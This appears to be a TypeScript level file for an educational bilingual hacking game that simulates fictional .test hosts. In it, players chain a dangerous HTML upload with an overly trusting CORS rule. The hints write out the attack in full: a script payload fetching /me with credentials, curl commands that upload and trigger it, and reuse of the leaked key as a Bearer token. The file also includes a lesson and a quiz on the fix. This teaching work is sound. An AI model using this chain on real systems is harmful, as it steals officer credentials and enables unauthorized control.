import { got, sent } from '../steps';
import { bearer, badJson, setPhase } from '../common';
import { cookies, html, json, notFound, readBody, text, type Req, type Res } from '../../net/http';
import { open } from '../../net/page';
import type { Mission } from '../types';

const SESSION = 'cs-5512af';
const KEY = 'seal-b81c07';

export const customs: Mission = {
  id: 'customs',
  title: { en: 'Nothing to declare', ru: 'Декларировать нечего' },
  weakness: { name: { en: 'An upload, then CORS', ru: 'Загрузка файла, потом CORS' }, cwe: 434 },
  chain: [
    { name: { en: 'Upload of a dangerous file', ru: 'Загрузка опасного файла' }, cwe: 434 },
    { name: { en: 'CORS that trusts a weak neighbour', ru: 'CORS, который верит слабому соседу' }, cwe: 942 },
  ],
  brief: {
    en: 'The customs of Polyn have learnt from the last weeks. Uploaded files are never run on the server, and the API answers only to sites of its own. An officer looks at every paper you send. Two patrols are already after the car.',
    ru: 'Таможня Полыни учла последние недели. Загруженные файлы на сервере больше не выполняются, а API отвечает только своим сайтам. Каждую присланную бумагу смотрит инспектор. За машиной уже едут два патруля.',
  },
  known: [
    { en: 'Papers: {{curl -d "name=list.pdf&data=ten carpets" http://papers.polyn.test/upload}}', ru: 'Бумаги: {{curl -d "name=list.pdf&data=ten carpets" http://papers.polyn.test/upload}}' },
    { en: 'The API: {{curl -i -H "Origin: http://pages.test" http://customs.polyn.test/me}}', ru: 'API: {{curl -i -H "Origin: http://pages.test" http://customs.polyn.test/me}}' },
    { en: 'Ask the officer to look: {{curl -d "name=list.pdf" http://papers.polyn.test/check}}', ru: 'Попросить инспектора посмотреть: {{curl -d "name=list.pdf" http://papers.polyn.test/check}}' },
    { en: 'Whatever a page of yours can read turns up here: {{http://catch.test/}}', ru: 'Всё, что смогла прочитать твоя страница, появится здесь: {{http://catch.test/}}' },
  ],
  hints: [
    {
      en: 'The API no longer greets strangers. Does it greet its neighbour? {{curl -i -H "Origin: http://papers.polyn.test" http://customs.polyn.test/me}}',
      ru: 'Чужих API больше не приветствует. А соседа? {{curl -i -H "Origin: http://papers.polyn.test" http://customs.polyn.test/me}}',
      done: got(/access-control-allow-origin: http:\/\/papers/),
    },
    {
      en: 'So a page that lives on papers.polyn.test may read it. Who decides what lives there? .php is refused, but which files can hold a page that runs in the browser?',
      ru: 'Значит, страница с papers.polyn.test может его читать. А кто решает, что там лежит? .php не берут, но в каких ещё файлах бывает страница, которая выполнится в браузере?',
      done: (a) => sent(/name=[\w.-]+\.(html?|svg)/i)(a) && got(/Saved/)(a),
    },
    {
      en: 'Upload a page: {{curl -d \'name=list.html&data=<script>fetch("http://customs.polyn.test/me",{credentials:"include"})</script>\' http://papers.polyn.test/upload}} Let the officer see it, {{curl -d "name=list.html" http://papers.polyn.test/check}}, and look at the catch: {{http://catch.test/}}',
      ru: 'Загрузи страницу: {{curl -d \'name=list.html&data=<script>fetch("http://customs.polyn.test/me",{credentials:"include"})</script>\' http://papers.polyn.test/upload}} Покажи её инспектору, {{curl -d "name=list.html" http://papers.polyn.test/check}}, и проверь улов: {{http://catch.test/}}',
      done: got(new RegExp(KEY)),
    },
    {
      en: `{{curl -H "Authorization: Bearer ${KEY}" -d '{"phase":"EW"}' http://customs.polyn.test/signals/M-13}}`,
      ru: `{{curl -H "Authorization: Bearer ${KEY}" -d '{"phase":"EW"}' http://customs.polyn.test/signals/M-13}}`,
    },
  ],
  route: ['W2', 'M-13', 'M-07', 'M-01', 'M-02', 'M-08', 'M-09', 'M-15', 'M-21', 'M-22', 'M-28', 'M-29', 'M-30', 'E4'],
  from: { kind: 'warehouse', name: { en: 'Customs yard', ru: 'Двор таможни' } },
  via: [{ after: 'M-08', place: { kind: 'market', name: { en: 'Spice row', ru: 'Ряд специй' } } }],
  to: { kind: 'hideout', name: { en: 'Steppe road', ru: 'Степная дорога' } },
  seed: 3,
  chase: {
    patrols: [
      { gate: 'W1', after: 2 },
      { gate: 'N3', after: 4 },
    ],
  },
  lesson: {
    en: 'Each half looked fine: files are not run on the server, strangers are not trusted. But trust in a site is trust in everybody who can put something there. When you find a place to leave a file, ask who believes its address: CORS, cookies for the whole domain, a list of allowed scripts.',
    ru: 'По отдельности всё выглядело хорошо: файлы на сервере не выполняются, чужим не верят. Но доверие к сайту — это доверие ко всем, кто может что-то туда положить. Если нашлось место, где можно оставить файл, спроси, кто верит его адресу: CORS, cookie на весь домен, список разрешённых скриптов.',
  },
  fix: {
    ask: { en: 'Which change breaks the chain for good?', ru: 'Какая правка разорвёт цепочку надёжно?' },
    options: [
      {
        code: `if (/<script/i.test(data)) return res.sendStatus(400);`,
        why: {
          en: '<img onerror=...>, <svg onload=...> and dozens more run without this word.',
          ru: '<img onerror=...>, <svg onload=...> и десятки других способов обходятся без этого слова.',
        },
      },
      {
        code: `const ALLOWED = [/\\.polyn\\.test$/];   // every site of ours`,
        why: { en: 'This trusts even more neighbours. The weakest of them decides.', ru: 'Так доверия получает ещё больше соседей, а решает самый слабый.' },
      },
      {
        code: `# files of visitors live on a domain of their own
papers-files.test:  Content-Disposition: attachment
                    X-Content-Type-Options: nosniff
# customs: CORS for http://desk.polyn.test and nobody else`,
        ok: true,
        why: {
          en: 'Files are downloaded and not opened, they live on a name nobody trusts, and the API lists only the one site that needs it.',
          ru: 'Файлы скачиваются, а не открываются, живут под именем, которому никто не верит, а в списке API остался один сайт, которому он и правда нужен.',
        },
      },
    ],
  },
  create: () => {
    const papers = new Map<string, string>();
    let caught: string[] = [];
    const me = (req: Req): Res => {
      const own = ['http://desk.polyn.test', 'http://papers.polyn.test'].includes(req.headers.origin);
      const cors = own ? { 'access-control-allow-origin': req.headers.origin, 'access-control-allow-credentials': 'true' } : {};
      if (cookies(req).officer !== SESSION) return json(401, { error: 'sign in first' }, cors);
      return json(200, { name: 'b.tamgin', role: 'officer', key: KEY }, cors);
    };
    return {
      hosts: {
        'papers.polyn.test': (req) => {
          if (req.path === '/') return text(200, 'Papers for the customs.\nPOST /upload  name, data. No .php, nothing is run here\nGET  /files/NAME\nPOST /check   name: an officer opens the file in a browser');
          const name = /^\/files\/([\w.-]+)$/.exec(req.path)?.[1];
          if (name) {
            const data = papers.get(name);
            if (data === undefined) return notFound();
            return /\.(html?|svg)$/i.test(name) ? html(200, data) : text(200, data, { 'content-type': 'application/octet-stream' });
          }
          if (req.path !== '/upload' && req.path !== '/check') return notFound();
          if (req.method !== 'POST') return json(405, { error: 'use POST' });
          const body = readBody(req) ?? {};
          const file = String(body.name ?? '');
          if (req.path === '/upload') {
            if (!/^[\w.-]{1,60}$/.test(file)) return text(400, 'name: letters, digits, dots and dashes');
            if (/\.(php\d?|phtml|phar)/i.test(file)) return text(400, 'Scripts for the server are not taken here any more.');
            if (papers.size >= 50) papers.delete([...papers.keys()][0]);
            papers.set(file, String(body.data ?? '').slice(0, 3000));
            return text(200, `Saved: http://papers.polyn.test/files/${file}`);
          }
          const data = papers.get(file);
          if (data === undefined) return json(404, { error: 'no such paper' });
          if (!/\.(html?|svg)$/i.test(file)) return text(200, 'The officer has downloaded the file and is bored.');
          const seen = open(data, { origin: 'http://papers.polyn.test', cookies: { 'customs.polyn.test': `officer=${SESSION}` }, load: (r) => (r.host !== 'customs.polyn.test' ? null : r.path === '/me' ? me(r) : notFound()) });
          caught = [...caught, ...seen.map((s) => `${file} asked ${s.url}\n${s.read ?? s.why}`)].slice(-5);
          return text(200, 'The officer has opened your page and seen nothing special.');
        },
        'customs.polyn.test': (req, ctx) => {
          if (req.path === '/') return text(200, 'Customs API.\nGET  /me             the officer and their key (cookie)\nPOST /signals/M-01   {"phase":"NS"} with a Bearer key');
          if (req.path === '/me') return me(req);
          const id = /^\/signals\/([\w-]+)$/.exec(req.path)?.[1];
          if (!id) return notFound();
          if (bearer(req.headers.authorization) !== KEY) return json(401, { error: 'no such key' });
          if (req.method !== 'POST') return json(405, { error: 'use POST' });
          const body = readBody(req);
          return body ? setPhase(ctx, id, body.phase) : badJson();
        },
        'catch.test': (req) => (req.path === '/' ? text(200, caught.join('\n\n') || 'Nothing yet.') : notFound()),
      },
    };
  },
};
